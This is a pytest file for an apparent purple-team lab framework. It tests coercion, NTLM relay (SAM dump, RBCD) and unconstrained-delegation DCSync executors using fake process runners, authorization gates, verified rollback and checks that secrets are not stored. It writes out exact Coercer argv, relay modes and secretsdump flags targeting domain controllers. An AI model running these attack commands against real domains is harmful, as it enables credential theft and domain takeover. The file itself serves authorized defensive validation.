"""T1c-2 listener trio: COERCION (coercion.py), NTLM-RELAY (ntlm_relay.py) and
UNCONSTRAINED-DELEG (unconstrained_deleg.py), plus the ProcessManager chassis
(process_manager.py).

Each technique is driven end-to-end with a scripted fake ProcessManager (the
background listener) + a fake CommandRunner (the synchronous coercion trigger /
rollback / DCSync), with ``config.poll_interval_s = 0`` so the bounded poll loop
never actually sleeps. The emitted receipt is asserted to be a well-formed
``adlab.plan003.proof.v1`` with the shape the harness scorer reads as *proved*:
correct schema/technique/class, the ``{host_id}`` scoring identity the facet keys
on, all steps ok, the right terminal kind with a token, and -- critically -- no
captured auth / relayed SAM / TGT / ccache / recovered secret anywhere.

The honest non-proved shapes are asserted too: a listener that never yields (a
bounded timeout) is an incomplete receipt (``inconclusive``), a denied gate stops
before any listener starts, and -- for NTLM-RELAY ldap_rbcd -- a VERIFIED RBCD
flush rollback is required (an unverified rollback leaves the receipt
``rollback_unverified``, never proved).
"""
from __future__ import annotations

import json
import sys
import time
from pathlib import Path

import pytest

from purplesploit.validation.config import ValidationConfig
from purplesploit.validation.findings import map_finding
from purplesploit.validation.executors import get_executor, is_implemented
from purplesploit.validation.executors.base import (
    ExecutorContext, CommandRunner, RunResult, AuthorizedLabProvider, Credential,
)
from purplesploit.validation.executors.process_manager import (
    ProcessManager, ProcHandle, SubprocessProcessManager, poll_for_capture,
)
from purplesploit.validation import proof


# ============================================================ fakes / helpers
class _FakePM(ProcessManager):
    """Scripted background process: start -> handle; read -> accumulating output;
    poll -> None (running) then a code; stop -> final output. ``on_start`` lets a
    test drop a loot/ccache artifact the moment the listener 'starts'."""

    def __init__(self, reads=None, poll_codes=None, on_start=None):
        self.reads = list(reads) if reads is not None else [""]
        self.poll_codes = list(poll_codes) if poll_codes is not None else [None]
        self.on_start = on_start
        self.started: list[list[str]] = []
        self.stopped: list[str] = []
        self._ri = 0
        self._pi = 0

    def start(self, argv, *, env=None, cwd=None) -> ProcHandle:
        self.started.append(list(argv))
        if self.on_start:
            self.on_start(list(argv), cwd)
        return ProcHandle(id=f"h{len(self.started)}")

    def read(self, handle) -> str:
        val = self.reads[min(self._ri, len(self.reads) - 1)]
        self._ri += 1
        return val

    def poll(self, handle):
        val = self.poll_codes[min(self._pi, len(self.poll_codes) - 1)]
        self._pi += 1
        return val

    def stop(self, handle) -> str:
        self.stopped.append(handle.id)
        return self.reads[min(self._ri, len(self.reads) - 1)]


class _KeyRunner(CommandRunner):
    """Scripted synchronous runner keyed on tool basename; impacket-rbcd is keyed
    on ``impacket-rbcd:<action>`` so flush and read can script different output."""

    def __init__(self, script=None):
        self.script = script or {}
        self.calls: list[list[str]] = []

    def run(self, argv, *, env=None, timeout=None, cwd=None) -> RunResult:
        self.calls.append(list(argv))
        name = Path(argv[0]).name
        if name == "impacket-rbcd" and "-action" in argv:
            key = f"impacket-rbcd:{argv[argv.index('-action') + 1]}"
            if key in self.script:
                return self.script[key]
        if name == "impacket-secretsdump" and "secretsdump" in self.script:
            return self.script["secretsdump"]
        return self.script.get(name, RunResult(returncode=0, stdout=""))


class _Deny(AuthorizedLabProvider):
    def __init__(self, op):
        super().__init__(True)
        self._op = op

    def authorize(self, op, detail):
        return "denied" if op == self._op else "not_required"


def _ctx(cfg, runner, tmp_path, pm, authorizer=None):
    return ExecutorContext(cfg, runner=runner,
                           authorizer=authorizer or AuthorizedLabProvider(True),
                           output_dir=tmp_path, proc_manager=pm)


def _cfg(host_aliases=None, **kw) -> ValidationConfig:
    base = dict(domain="north.sevenkingdoms.local", dc_ip="10.0.0.11",
                username="jon.snow", password="iknownothing",
                poll_interval_s=0, tool_timeout_s=5,
                host_aliases=host_aliases or {})
    base.update(kw)
    return ValidationConfig(**base)


# ============================================================ ProcessManager chassis
def test_poll_for_capture_returns_on_marker_without_sleeping():
    pm = _FakePM(reads=["... NORTH/DC01$ authenticated ..."])
    slept = []
    out, captured = poll_for_capture(
        pm, ProcHandle("h1"), success=lambda o: "DC01$" in o,
        interval_s=99, timeout_s=99, sleep=lambda s: slept.append(s))
    assert captured is True and "DC01$" in out
    assert slept == []                      # success on first read -> never sleeps


def test_poll_for_capture_times_out_without_sleeping():
    # Listener never yields; timeout_s = 0 -> the deadline is immediately reached.
    pm = _FakePM(reads=[""], poll_codes=[None])
    slept = []
    out, captured = poll_for_capture(
        pm, ProcHandle("h1"), success=lambda o: "never" in o,
        interval_s=99, timeout_s=0, sleep=lambda s: slept.append(s))
    assert captured is False
    assert slept == []                      # bounded timeout -> honest no-capture


def test_poll_for_capture_stops_when_listener_exits():
    # read never matches and the listener process exits (poll -> code) -> no capture.
    pm = _FakePM(reads=[""], poll_codes=[1])
    out, captured = poll_for_capture(
        pm, ProcHandle("h1"), success=lambda o: "x" in o,
        interval_s=0, timeout_s=99)
    assert captured is False


def test_executor_context_defaults_proc_manager():
    # Additive contract: an ExecutorContext built without proc_manager still gets a
    # real one (no regression for the 8 synchronous executors / existing call sites).
    ctx = ExecutorContext(_cfg(), runner=_KeyRunner(), authorizer=AuthorizedLabProvider(True),
                          output_dir=Path("."))
    assert isinstance(ctx.proc_manager, SubprocessProcessManager)


def test_background_listener_stdin_stays_open_until_stop():
    pm = SubprocessProcessManager()
    handle = pm.start([sys.executable, "-c",
                       "import sys; print('ready', flush=True); "
                       "sys.stdin.readline(); print('stdin_closed')"])
    try:
        _, ready = poll_for_capture(
            pm, handle, success=lambda out: "ready" in out,
            interval_s=0.01, timeout_s=2)
        assert ready
        time.sleep(0.05)
        assert pm.poll(handle) is None
    finally:
        pm.stop(handle)


# ============================================================ COERCION
def _coerce_finding(host="dc01.north.sevenkingdoms.local"):
    return map_finding({"finding_id": "AR-c1", "host": host, "category": "coerce",
                        "severity": "high", "rule_id": "promoted-coerce-signal",
                        "line": f"coercion signal on {host}"})


def _coerce_captured_output(sam="dc01$"):
    return f"[*] SMBD-Thread-3: Received connection from 10.0.0.11\n" \
           f"[*] Authenticating against smb://10.0.0.5 as NORTH/{sam.upper()} SUCCEED\n"


def test_coercion_maps_and_defaults(tmp_path):
    f = _coerce_finding()
    assert f.technique == "COERCION" and is_implemented("COERCION")
    cfg = _cfg()
    specs = {s.name: s for s in get_executor("COERCION").param_specs(
        _ctx(cfg, _KeyRunner(), tmp_path, _FakePM()), f)}
    assert specs["victim_dc"].recommended == f.host
    assert specs["listener_host"].recommended == ""          # framework-managed default
    assert specs["method"].recommended == "auto"


def test_coercion_proved_shaped_receipt(tmp_path):
    cfg = _cfg(host_aliases={"dc01.north.sevenkingdoms.local": {"host_id": "dc01"}})
    pm = _FakePM(reads=[_coerce_captured_output("dc01$")])
    runner = _KeyRunner()
    receipt = get_executor("COERCION").run(_ctx(cfg, runner, tmp_path, pm), _coerce_finding())
    assert receipt["schema"] == proof.PROOF_SCHEMA
    assert receipt["technique"] == "COERCION" and receipt["class"] == "coerce"
    assert receipt["target"].get("host_id") == "dc01"        # facet keys on {host_id}
    assert receipt["complete"] is True
    assert receipt["steps"] and all(s["ok"] for s in receipt["steps"])
    assert receipt["mutation"]["applied"] is False           # non-mutating: no rollback
    tf = receipt["terminal_fact"]
    assert tf and tf["kind"] == "authn_success" and tf["ok"] is True and tf["proof_token"]
    # listener was started AND stopped, and the trigger fired.
    assert pm.started and pm.stopped
    assert any(Path(c[0]).name == "coercer" for c in runner.calls)   # lowercase Kali binary


def test_coercion_no_capture_is_inconclusive(tmp_path):
    cfg = _cfg(host_aliases={"dc01.north.sevenkingdoms.local": {"host_id": "dc01"}},
               tool_timeout_s=0)               # bounded poll elapses immediately
    pm = _FakePM(reads=[""], poll_codes=[None])
    receipt = get_executor("COERCION").run(_ctx(cfg, _KeyRunner(), tmp_path, pm), _coerce_finding())
    assert receipt["complete"] is False
    assert receipt["terminal_fact"] is None
    assert "coercion_no_capture" in receipt["errors"]
    assert pm.stopped                           # listener still cleaned up


def test_coercion_gate_denied_inconclusive(tmp_path):
    cfg = _cfg(host_aliases={"dc01.north.sevenkingdoms.local": {"host_id": "dc01"}})
    pm = _FakePM(reads=[_coerce_captured_output()])
    receipt = get_executor("COERCION").run(
        _ctx(cfg, _KeyRunner(), tmp_path, pm, _Deny("coerce")), _coerce_finding())
    assert receipt["gate"]["classifier"] == "denied"
    assert receipt["complete"] is False and receipt["terminal_fact"] is None
    assert pm.started == []                      # listener never started on denial


def test_coercion_no_secret_in_receipt(tmp_path):
    cfg = _cfg(host_aliases={"dc01.north.sevenkingdoms.local": {"host_id": "dc01"}},
               password="S3cr3tPassw0rd!")
    pm = _FakePM(reads=[_coerce_captured_output()])
    receipt = get_executor("COERCION").run(_ctx(cfg, _KeyRunner(), tmp_path, pm), _coerce_finding())
    blob = json.dumps(receipt)
    assert "S3cr3tPassw0rd!" not in blob         # operator password masked in trigger argv


def test_coercion_operator_override_method_and_listener(tmp_path):
    cfg = _cfg(host_aliases={"dc01.north.sevenkingdoms.local": {"host_id": "dc01"}})
    pm = _FakePM(reads=[_coerce_captured_output()])
    runner = _KeyRunner()
    get_executor("COERCION").run(
        _ctx(cfg, runner, tmp_path, pm), _coerce_finding(),
        overrides={"method": "petitpotam", "listener_host": "10.0.0.250"})
    trig = next(c for c in runner.calls if Path(c[0]).name == "coercer")
    assert trig[trig.index("--filter-method-name") + 1] == "EfsRpcOpenFileRaw"
    assert "10.0.0.250" in trig                  # coercion points at the operator listener


# ------------------------------------------------- T6/S3 coercion extras + redact fix
def test_coercion_shadowcoerce_argv():
    from purplesploit.validation.executors.coercion import coercion_trigger_argv, COERCION_METHODS
    assert "shadowcoerce" in COERCION_METHODS
    argv = coercion_trigger_argv("shadowcoerce", "dc01", "10.0.0.250", _cfg())
    assert argv[:2] == ["coercer", "coerce"]
    assert argv[argv.index("--filter-method-name") + 1] == "IsPathShadowCopied"  # MS-FSRVP
    assert "dc01" in argv and "10.0.0.250" in argv


def test_webdav_coercion_is_a_listener_format_through_an_existing_vector():
    # WebDAV coercion is NOT a distinct method: an <host>@80/<path> listener on
    # petitpotam/dfscoerce makes the target's WebClient authenticate over HTTP.
    from purplesploit.validation.executors.coercion import coercion_trigger_argv
    argv = coercion_trigger_argv("dfscoerce", "dc01", "10.0.0.250@80/x", _cfg())
    assert "10.0.0.250@80/x" in argv                # the WebDAV listener rides the real vector


def test_redact_masks_coercer_double_dash_hashes():
    # review HIGH: Coercer's --hashes (double-dash) was NOT masked by redact_argv -> a leak.
    from purplesploit.validation.executors.base import redact_argv
    out = redact_argv(["coercer", "coerce", "--hashes", "aad3b435:deadbeefcafe", "-t", "dc01"])
    assert "aad3b435:deadbeefcafe" not in out and "***" in out


# ============================================================ NTLM-RELAY
def _relay_finding(host="srv02.north.sevenkingdoms.local"):
    return map_finding({"finding_id": "AR-r1", "host": host, "category": "relay",
                        "severity": "high", "rule_id": "promoted-relay-candidate",
                        "line": f"relay candidate on {host}"})


def _relay_overrides(mode, **extra):
    params = {"mode": mode}
    if mode == "ldap_rbcd":
        params.update(delegate_from="relay_user", callback_name="relaybox", http_port="445")
    params.update(extra)
    return params


_LDAP_AUTH = ("Authenticating connection from NORTH/DC01$ against "
              "ldap://srv02 SUCCEED [1]\n")


def _write_loot(tmp_path, name="10.0.0.22_samhashes.sam"):
    loot = Path(tmp_path) / "loot"
    loot.mkdir(parents=True, exist_ok=True)
    (loot / name).write_text(
        "Administrator:500:" + "a" * 32 + ":" + "b" * 32 + ":::\n",
        encoding="utf-8")
    return loot / name


def test_relay_maps_and_defaults(tmp_path):
    f = _relay_finding()
    assert f.technique == "NTLM-RELAY" and is_implemented("NTLM-RELAY")
    cfg = _cfg()
    specs = {s.name: s for s in get_executor("NTLM-RELAY").param_specs(
        _ctx(cfg, _KeyRunner(), tmp_path, _FakePM()), f)}
    assert specs["relay_target"].recommended == f.host
    assert specs["mode"].recommended == "smb_sam"
    assert specs["method"].recommended == "auto"


def test_relay_smb_sam_proved_shaped_receipt(tmp_path):
    cfg = _cfg(host_aliases={"srv02.north.sevenkingdoms.local": {"host_id": "srv02"}})
    _write_loot(tmp_path)                        # the relay dumped SAM -> loot artifact
    pm = _FakePM(reads=["[*] Dumping SAM hashes"])
    receipt = get_executor("NTLM-RELAY").run(_ctx(cfg, _KeyRunner(), tmp_path, pm), _relay_finding())
    assert receipt["technique"] == "NTLM-RELAY" and receipt["class"] == "relay"
    assert receipt["target"].get("host_id") == "srv02"
    assert receipt["complete"] is True
    assert receipt["steps"] and all(s["ok"] for s in receipt["steps"])
    assert receipt["mutation"]["applied"] is False           # smb_sam is read-only
    tf = receipt["terminal_fact"]
    assert tf and tf["kind"] == "replication_dump" and tf["ok"] is True and tf["proof_token"]


def test_relay_smb_sam_no_loot_is_inconclusive(tmp_path):
    cfg = _cfg(host_aliases={"srv02.north.sevenkingdoms.local": {"host_id": "srv02"}},
               tool_timeout_s=0)
    pm = _FakePM(reads=[""], poll_codes=[None])  # no loot file ever appears
    receipt = get_executor("NTLM-RELAY").run(_ctx(cfg, _KeyRunner(), tmp_path, pm), _relay_finding())
    assert receipt["complete"] is False
    assert receipt["terminal_fact"]["classification"] == "no_auth_landed"
    assert receipt["terminal_fact"]["ok"] is False
    assert "no_auth_landed" in receipt["errors"]


def test_relay_ldap_rbcd_proved_with_verified_rollback(tmp_path):
    cfg = _cfg(host_aliases={"dc01.north.sevenkingdoms.local": {"host_id": "dc01"}})
    pm = _FakePM(reads=[_LDAP_AUTH + "[*] Delegation rights modified successfully!"])
    runner = _relay_runner(written=True)
    receipt = get_executor("NTLM-RELAY").run(
        _ctx(cfg, runner, tmp_path, pm), _relay_finding("dc01.north.sevenkingdoms.local"),
        overrides=_relay_overrides("ldap_rbcd"))
    assert receipt["target"].get("host_id") == "dc01"
    assert receipt["complete"] is True
    assert receipt["steps"] and all(s["ok"] for s in receipt["steps"])
    assert receipt["mutation"]["applied"] is True            # RBCD written via relay
    assert receipt["mutation"]["rollback"]["verified"] is True
    assert "rollback_unverified" not in receipt["errors"]
    tf = receipt["terminal_fact"]
    assert tf and tf["kind"] == "rbcd_access" and tf["ok"] is True and tf["proof_token"]
    actions = ["get" if "get" in c else "set" for c in runner.calls
               if Path(c[0]).name == "bloodyAD"]
    assert actions == ["get", "get", "set", "get"]
    assert all("DC01$" in c for c in runner.calls if Path(c[0]).name == "bloodyAD")


def test_relay_ldap_rbcd_unverified_rollback_is_inconclusive(tmp_path):
    cfg = _cfg(host_aliases={"dc01.north.sevenkingdoms.local": {"host_id": "dc01"}})
    pm = _FakePM(reads=[_LDAP_AUTH + "[*] Delegation rights modified successfully!"])
    runner = _relay_runner(written=True, rollback_verifies=False)
    receipt = get_executor("NTLM-RELAY").run(
        _ctx(cfg, runner, tmp_path, pm), _relay_finding("dc01.north.sevenkingdoms.local"),
        overrides=_relay_overrides("ldap_rbcd"))
    assert receipt["mutation"]["applied"] is True
    assert receipt["mutation"]["rollback"]["performed"] is True
    assert receipt["mutation"]["rollback"]["verified"] is False
    assert "rollback_unverified" in receipt["errors"]


def test_relay_gate_denied_inconclusive(tmp_path):
    cfg = _cfg(host_aliases={"srv02.north.sevenkingdoms.local": {"host_id": "srv02"}})
    pm = _FakePM(reads=["[*] Dumping SAM hashes"])
    receipt = get_executor("NTLM-RELAY").run(
        _ctx(cfg, _KeyRunner(), tmp_path, pm, _Deny("relay")), _relay_finding())
    assert receipt["gate"]["classifier"] == "denied"
    assert receipt["complete"] is False and receipt["terminal_fact"] is None
    assert pm.started == []


def test_relay_no_secret_in_receipt(tmp_path):
    cfg = _cfg(host_aliases={"srv02.north.sevenkingdoms.local": {"host_id": "srv02"}},
               password="R3layP@ss!")
    loot = _write_loot(tmp_path)
    loot.write_text("Administrator:500:aad3b435b51404eeaad3b435b51404ee:CAFED00Dsecrethash:::\n",
                    encoding="utf-8")
    pm = _FakePM(reads=["[*] Dumping SAM hashes"])
    receipt = get_executor("NTLM-RELAY").run(_ctx(cfg, _KeyRunner(), tmp_path, pm), _relay_finding())
    blob = json.dumps(receipt)
    assert "R3layP@ss!" not in blob               # operator password never stored
    assert "CAFED00Dsecrethash" not in blob       # relayed SAM content never read in


# ============================================================ UNCONSTRAINED-DELEG
def _unconstrained_finding(host="dc01.north.sevenkingdoms.local"):
    return map_finding({"finding_id": "AR-u1", "host": host, "category": "delegation",
                        "severity": "high",
                        "line": f"UNCONSTRAINED DELEGATION on {host}"})


def _write_ccache(tmp_path, sam="dc01$"):
    p = Path(tmp_path) / f"{sam}.ccache"
    p.write_bytes(b"\x05\x04fake-kerberos-ticket-blob")
    return p


def _unc_cfg(**kw):
    return _cfg(nt_hash="b" * 32, **kw)


def _unc_overrides():
    return {"unconstrained_host": "capture.north.sevenkingdoms.local"}


_KLIST_DC_TGT = (
    "Ticket cache: FILE:/private/ccache\n"
    "Default principal: dc01$@NORTH.SEVENKINGDOMS.LOCAL\n\n"
    "Valid starting     Expires            Service principal\n"
    "11/30/26 10:00:00  12/01/26 10:00:00  "
    "krbtgt/NORTH.SEVENKINGDOMS.LOCAL@NORTH.SEVENKINGDOMS.LOCAL\n"
)


def _unc_runner(secretsdump=None, klist=_KLIST_DC_TGT):
    return _KeyRunner({"klist": RunResult(0, stdout=klist),
                       "secretsdump": secretsdump or RunResult(0, stdout=_DCSYNC_OK)})


_DCSYNC_OK = ("[*] Dumping Domain Credentials (domain\\uid:rid:lmhash:nthash)\n"
              "krbtgt:502:aad3b435b51404eeaad3b435b51404ee:"
              "0123456789abcdef0123456789abcdef:::\n")


def test_unconstrained_maps_and_defaults(tmp_path):
    f = _unconstrained_finding()
    assert f.technique == "UNCONSTRAINED-DELEG" and is_implemented("UNCONSTRAINED-DELEG")
    cfg = _cfg()
    specs = {s.name: s for s in get_executor("UNCONSTRAINED-DELEG").param_specs(
        _ctx(cfg, _KeyRunner(), tmp_path, _FakePM()), f)}
    assert specs["victim_dc"].recommended == f.host
    assert specs["unconstrained_host"].recommended == ""     # operator-supplied
    assert specs["unconstrained_host"].required is True
    assert specs["method"].recommended == "auto"


def test_unconstrained_proved_shaped_receipt(tmp_path):
    cfg = _unc_cfg(host_aliases={"dc01.north.sevenkingdoms.local": {"host_id": "dc01"}})
    pm = _FakePM(reads=["[*] Got ticket for DC01$"],
                 on_start=lambda _argv, cwd: _write_ccache(cwd, "dc01$"))
    runner = _unc_runner()
    receipt = get_executor("UNCONSTRAINED-DELEG").run(
        _ctx(cfg, runner, tmp_path, pm), _unconstrained_finding(),
        overrides=_unc_overrides())
    assert receipt["technique"] == "UNCONSTRAINED-DELEG" and receipt["class"] == "delegation"
    assert receipt["target"].get("host_id") == "dc01"
    assert receipt["complete"] is True
    assert receipt["steps"] and all(s["ok"] for s in receipt["steps"])
    assert receipt["mutation"]["applied"] is False           # DCSync is a read
    tf = receipt["terminal_fact"]
    assert tf and tf["kind"] == "replication_dump" and tf["ok"] is True and tf["proof_token"]
    # secretsdump ran with -k -no-pass (ticket-backed DCSync).
    sd = next(c for c in runner.calls if Path(c[0]).name == "impacket-secretsdump")
    assert "-k" in sd and "-no-pass" in sd
    listener, = pm.started
    assert "-hashes" in listener and "--target" not in listener
    assert not list(tmp_path.glob("unconstrained-*"))  # bearer cache removed


def test_unconstrained_scopes_dcsync_when_full_dump_is_restricted(tmp_path):
    class _FallbackRunner(_KeyRunner):
        def __init__(self):
            super().__init__({"klist": RunResult(0, stdout=_KLIST_DC_TGT)})
            self.dumps = 0

        def run(self, argv, *, env=None, timeout=None, cwd=None):
            if Path(argv[0]).name == "impacket-secretsdump":
                self.calls.append(list(argv))
                self.dumps += 1
                if self.dumps == 1:
                    return RunResult(0, stdout="Policy SPN target name validation might be restricting full DRSUAPI dump")
                return RunResult(0, stdout=_DCSYNC_OK)
            return super().run(argv, env=env, timeout=timeout, cwd=cwd)

    pm = _FakePM(reads=["[*] Got ticket for DC01$"],
                 on_start=lambda _argv, cwd: _write_ccache(cwd, "dc01$"))
    runner = _FallbackRunner()
    receipt = get_executor("UNCONSTRAINED-DELEG").run(
        _ctx(_unc_cfg(), runner, tmp_path, pm), _unconstrained_finding(),
        overrides=_unc_overrides())
    assert receipt["complete"] is True
    dumps = [call for call in runner.calls
             if Path(call[0]).name == "impacket-secretsdump"]
    assert len(dumps) == 2
    assert "-just-dc-user" not in dumps[0]
    assert dumps[1][dumps[1].index("-just-dc-user") + 1] == "krbtgt"


def test_unconstrained_no_tgt_is_inconclusive(tmp_path):
    cfg = _unc_cfg(host_aliases={"dc01.north.sevenkingdoms.local": {"host_id": "dc01"}},
               tool_timeout_s=0)
    pm = _FakePM(reads=[""], poll_codes=[None])  # no ccache ever captured
    runner = _unc_runner()
    receipt = get_executor("UNCONSTRAINED-DELEG").run(
        _ctx(cfg, runner, tmp_path, pm), _unconstrained_finding(),
        overrides=_unc_overrides())
    assert receipt["complete"] is False and receipt["terminal_fact"] is None
    assert "unconstrained_no_tgt" in receipt["errors"]
    # DCSync must not run without a captured ticket.
    assert not any(Path(c[0]).name == "impacket-secretsdump" for c in runner.calls)


def test_unconstrained_coercer_usage_is_not_a_successful_trigger(tmp_path):
    pm = _FakePM(reads=["Got ticket for DC01$"],
                 on_start=lambda _argv, cwd: _write_ccache(cwd, "dc01$"))
    runner = _unc_runner()
    runner.script["coercer"] = RunResult(0, stdout="usage: coercer coerce [-h]\n")
    receipt = get_executor("UNCONSTRAINED-DELEG").run(
        _ctx(_unc_cfg(), runner, tmp_path, pm),
        _unconstrained_finding(), overrides=_unc_overrides())
    assert receipt["complete"] is False
    assert "coercion_trigger_failed" in receipt["errors"]
    assert not any(call[0] == "impacket-secretsdump" for call in runner.calls)


def test_unconstrained_stale_cache_from_previous_run_cannot_prove_capture(tmp_path):
    _write_ccache(tmp_path, "dc01$")
    pm = _FakePM(reads=["Got ticket for DC01$"], poll_codes=[1])
    runner = _unc_runner()
    receipt = get_executor("UNCONSTRAINED-DELEG").run(
        _ctx(_unc_cfg(tool_timeout_s=0), runner, tmp_path, pm),
        _unconstrained_finding(), overrides=_unc_overrides())
    assert receipt["complete"] is False
    assert "unconstrained_no_tgt" in receipt["errors"]
    assert not any(call[0] == "impacket-secretsdump" for call in runner.calls)


@pytest.mark.parametrize("klist", [
    _KLIST_DC_TGT.replace("dc01$@", "other$@"),
    _KLIST_DC_TGT.replace("krbtgt/NORTH.SEVENKINGDOMS.LOCAL", "cifs/fileserver"),
])
def test_unconstrained_wrong_cache_identity_or_service_is_rejected(tmp_path, klist):
    pm = _FakePM(reads=["Got ticket for DC01$"], poll_codes=[1],
                 on_start=lambda _argv, cwd: _write_ccache(cwd))
    runner = _unc_runner(klist=klist)
    receipt = get_executor("UNCONSTRAINED-DELEG").run(
        _ctx(_unc_cfg(tool_timeout_s=0), runner, tmp_path, pm),
        _unconstrained_finding(), overrides=_unc_overrides())
    assert receipt["complete"] is False
    assert "unconstrained_no_tgt" in receipt["errors"]


def test_unconstrained_banner_without_complete_krbtgt_record_is_not_proof(tmp_path):
    pm = _FakePM(reads=["Got ticket for DC01$"],
                 on_start=lambda _argv, cwd: _write_ccache(cwd))
    runner = _unc_runner(RunResult(0, stdout="Dumping Domain Credentials\nkrbtgt:502:"))
    receipt = get_executor("UNCONSTRAINED-DELEG").run(
        _ctx(_unc_cfg(), runner, tmp_path, pm),
        _unconstrained_finding(), overrides=_unc_overrides())
    assert receipt["complete"] is False
    assert "dcsync_failed" in receipt["errors"]


def test_unconstrained_requires_controlled_service_key_before_listener(tmp_path):
    pm = _FakePM()
    receipt = get_executor("UNCONSTRAINED-DELEG").run(
        _ctx(_cfg(), _KeyRunner(), tmp_path, pm),
        _unconstrained_finding(), overrides=_unc_overrides())
    assert receipt["complete"] is False
    assert "unconstrained_service_binding_required" in receipt["errors"]
    assert pm.started == []


def test_unconstrained_dcsync_fails_is_not_proved(tmp_path):
    cfg = _unc_cfg(host_aliases={"dc01.north.sevenkingdoms.local": {"host_id": "dc01"}})
    pm = _FakePM(reads=["[*] Got ticket for DC01$"],
                 on_start=lambda _argv, cwd: _write_ccache(cwd, "dc01$"))
    runner = _unc_runner(RunResult(1, stdout="[-] DCSync failed: access denied"))
    receipt = get_executor("UNCONSTRAINED-DELEG").run(
        _ctx(cfg, runner, tmp_path, pm), _unconstrained_finding(),
        overrides=_unc_overrides())
    assert receipt["complete"] is False and receipt["terminal_fact"] is None
    assert "dcsync_failed" in receipt["errors"]
    assert any(s["name"] == "dcsync" and s["ok"] is False for s in receipt["steps"])


def test_unconstrained_gate_denied_inconclusive(tmp_path):
    cfg = _unc_cfg(host_aliases={"dc01.north.sevenkingdoms.local": {"host_id": "dc01"}})
    pm = _FakePM(reads=["[*] Got ticket for DC01$"])
    receipt = get_executor("UNCONSTRAINED-DELEG").run(
        _ctx(cfg, _KeyRunner(), tmp_path, pm, _Deny("coerce")), _unconstrained_finding(),
        overrides=_unc_overrides())
    assert receipt["gate"]["classifier"] == "denied"
    assert receipt["complete"] is False and receipt["terminal_fact"] is None
    assert pm.started == []


def test_unconstrained_no_secret_in_receipt(tmp_path):
    cfg = _unc_cfg(host_aliases={"dc01.north.sevenkingdoms.local": {"host_id": "dc01"}},
               password="Unc0nstr@ined!")
    pm = _FakePM(reads=["[*] Got ticket for DC01$"],
                 on_start=lambda _argv, cwd: _write_ccache(cwd, "dc01$"))
    runner = _unc_runner()
    receipt = get_executor("UNCONSTRAINED-DELEG").run(
        _ctx(cfg, runner, tmp_path, pm), _unconstrained_finding(),
        overrides=_unc_overrides())
    blob = json.dumps(receipt)
    assert "Unc0nstr@ined!" not in blob            # operator password never stored
    assert cfg.nt_hash not in blob                   # service key never stored
    assert "0123456789abcdef0123456789abcdef" not in blob   # DCSync hash never stored
    assert ".ccache" not in blob                   # captured-ticket path never stored


# ============================================================ Relay R1 regressions
@pytest.mark.parametrize("method,vector", [
    ("petitpotam", "EfsRpcOpenFileRaw"),
    ("printerbug", "RpcRemoteFindFirstPrinterChangeNotification"),
    ("dfscoerce", "NetrDfsRemoveStdRoot"),
    ("shadowcoerce", "IsPathShadowCopied"),
])
@pytest.mark.parametrize("use_hash", [False, True])
def test_coercion_single_vectors_use_coercer(method, vector, use_hash):
    from purplesploit.validation.executors.coercion import coercion_trigger_argv
    from purplesploit.validation.executors.base import redact_argv
    secret = "aad3b435:deadbeef" if use_hash else "P@ssw0rd!"
    cfg = _cfg(nt_hash=secret) if use_hash else _cfg(password=secret)
    flag = "--hashes" if use_hash else "-p"
    argv = coercion_trigger_argv(method, "dc01", "10.0.0.250", cfg)
    assert argv == [
        "coercer", "coerce", "-u", cfg.username, "-d", cfg.domain, flag, secret,
        "--dc-ip", cfg.dc_ip, "-l", "10.0.0.250", "-t", "dc01",
        "--filter-method-name", vector, "--always-continue",
    ]
    assert not any(arg.endswith(".py") for arg in argv)
    assert secret not in redact_argv(argv)


def test_coercion_auto_remains_unfiltered_multiplexer():
    from purplesploit.validation.executors.coercion import coercion_trigger_argv
    argv = coercion_trigger_argv("auto", "dc01", "10.0.0.250", _cfg())
    assert argv[:2] == ["coercer", "coerce"]
    assert not any(arg.startswith("--filter-") for arg in argv)
    assert "--always-continue" in argv
    assert argv[argv.index("--dc-ip") + 1] == _cfg().dc_ip


def test_coercion_accepts_stored_bare_nt_hash():
    from purplesploit.validation.executors.coercion import coercion_trigger_argv
    from purplesploit.validation.executors.base import redact_argv
    material = "ab" * 16
    argv = coercion_trigger_argv("petitpotam", "dc01.example.test",
                                 "listener.example.test", _cfg(nt_hash=material))
    assert argv[argv.index("--hashes") + 1] == ":" + material
    assert material not in " ".join(redact_argv(argv))


class _RelayRunner(_KeyRunner):
    def __init__(self, script=None, *, written=False, rollback_verifies=True):
        super().__init__(script)
        self.written = written
        self.rollback_verifies = rollback_verifies
        self.rbcd_reads = 0

    def run(self, argv, *, env=None, timeout=None, cwd=None, input_data=None):
        if Path(argv[0]).name != "bloodyAD":
            return super().run(argv, env=env, timeout=timeout, cwd=cwd)
        self.calls.append(list(argv))
        if "get" in argv:
            self.rbcd_reads += 1
            present = self.written and self.rbcd_reads > 1
            if "set" in [c for call in self.calls for c in call]:
                present = not self.rollback_verifies
            row = {"distinguishedName": "CN=DC01,DC=north"}
            if present:
                row["msDS-AllowedToActOnBehalfOfOtherIdentity"] = ["opaque-security-descriptor"]
            return RunResult(0, stdout=json.dumps([row]))
        if "set" in argv:
            return RunResult(0)
        return RunResult(1)


def _relay_runner(trigger=None, *, written=False, rollback_verifies=True):
    return _RelayRunner({
        # Coercer's green ERROR_BAD_NETPATH is not a trigger failure.
        "coercer": trigger if trigger is not None else RunResult(1, stdout="ERROR_BAD_NETPATH"),
    }, written=written, rollback_verifies=rollback_verifies)


@pytest.mark.parametrize("technique,finding", [
    ("COERCION", _coerce_finding),
    ("NTLM-RELAY", _relay_finding),
    ("UNCONSTRAINED-DELEG", _unconstrained_finding),
])
def test_framework_listener_uses_routed_local_address(
    tmp_path, monkeypatch, technique, finding
):
    from purplesploit.validation import netresolve

    monkeypatch.setattr(netresolve, "routed_listener_ip", lambda _dc: "10.0.0.250")
    runner = _relay_runner()
    unc = technique == "UNCONSTRAINED-DELEG"
    cfg = _unc_cfg(tool_timeout_s=0) if unc else _cfg(tool_timeout_s=0)
    pm = _FakePM(poll_codes=[1])
    get_executor(technique).run(
        _ctx(cfg, runner, tmp_path, pm), finding(),
        overrides=_unc_overrides() if unc else None,
    )
    trigger = next(call for call in runner.calls if Path(call[0]).name == "coercer")
    assert trigger[trigger.index("-l") + 1] == (
        "capture.north.sevenkingdoms.local" if unc else "10.0.0.250")
    if unc:
        assert pm.started[0][pm.started[0].index("-ip") + 1] == "10.0.0.250"


@pytest.mark.parametrize("technique,finding", [
    ("COERCION", _coerce_finding),
    ("NTLM-RELAY", _relay_finding),
    ("UNCONSTRAINED-DELEG", _unconstrained_finding),
])
